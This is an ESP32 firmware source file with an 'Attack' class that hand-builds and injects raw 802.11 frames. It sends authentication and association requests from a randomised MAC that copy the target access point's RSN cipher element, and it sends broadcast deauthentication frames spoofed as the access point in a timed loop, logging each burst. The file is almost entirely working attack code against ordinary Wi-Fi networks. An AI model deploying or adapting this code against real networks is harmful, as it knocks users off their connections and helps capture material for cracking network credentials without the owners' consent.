#include "attack.h"
#include "store.h"
#include <esp_wifi.h>
#include <esp_system.h>

Attack gAtk;

void Attack::begin() {
    randomMac();
}

void Attack::randomMac() {
    for (uint8_t i = 0; i < 6; i++) _mac[i] = (uint8_t)esp_random();
    _mac[0] = (_mac[0] & 0xFE) | 0x02;      // locally administered, unicast
}

static void put16(uint8_t* p, uint16_t v) { p[0] = v & 0xFF; p[1] = v >> 8; }

bool Attack::auth(const ApInfo& ap) {
    uint8_t f[30];
    memset(f, 0, sizeof(f));
    f[0] = 0xB0;                             // management, authentication
    f[1] = 0x00;
    memcpy(f + 4, ap.bssid, 6);
    memcpy(f + 10, _mac, 6);
    memcpy(f + 16, ap.bssid, 6);
    put16(f + 24, 0x0000);                   // open system
    put16(f + 26, 0x0001);                   // transaction 1
    put16(f + 28, 0x0000);                   // success
    return esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof(f), false) == ESP_OK;
}

bool Attack::assoc(const ApInfo& ap) {
    uint8_t f[200];
    memset(f, 0, sizeof(f));

    f[0] = 0x00;                             // management, association request
    f[1] = 0x00;
    memcpy(f + 4, ap.bssid, 6);
    memcpy(f + 10, _mac, 6);
    memcpy(f + 16, ap.bssid, 6);
    put16(f + 22, 0x0000);
    put16(f + 24, 0x0411);                   // ESS + privacy + short preamble
    put16(f + 26, 0x000a);                   // listen interval

    uint16_t p = 28;
    uint8_t l = (uint8_t)strlen(ap.ssid);
    f[p++] = 0;  f[p++] = l;  memcpy(f + p, ap.ssid, l); p += l;

    f[p++] = 1;  f[p++] = 8;
    const uint8_t rates[8] = { 0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24 };
    memcpy(f + p, rates, 8); p += 8;

    f[p++] = 50; f[p++] = 2; f[p++] = 0x30; f[p++] = 0x48;

    // the AP only talks RSN to a client that claims the same cipher suite
    if (ap.rsnLen) { f[p++] = 48; f[p++] = ap.rsnLen; memcpy(f + p, ap.rsn, ap.rsnLen); p += ap.rsnLen; }

    if (p > sizeof(f)) return false;
    return esp_wifi_80211_tx(WIFI_IF_STA, f, p, false) == ESP_OK;
}

void Attack::deauth(const uint8_t* bssid, uint16_t count, uint16_t gapMs) {
    uint8_t f[26];
    memset(f, 0, sizeof(f));
    f[0] = 0xC0;
    f[1] = 0x00;
    memset(f + 4, 0xFF, 6);
    memcpy(f + 10, bssid, 6);
    memcpy(f + 16, bssid, 6);
    f[24] = 0x07;
    f[25] = 0x00;

    for (uint16_t i = 0; i < count; i++) {
        esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof(f), false);
        delay(gapMs);
    }
    Serial.printf("[atk] deauth %u\n", count);
    gStore.logf("deauth %u", count);
}
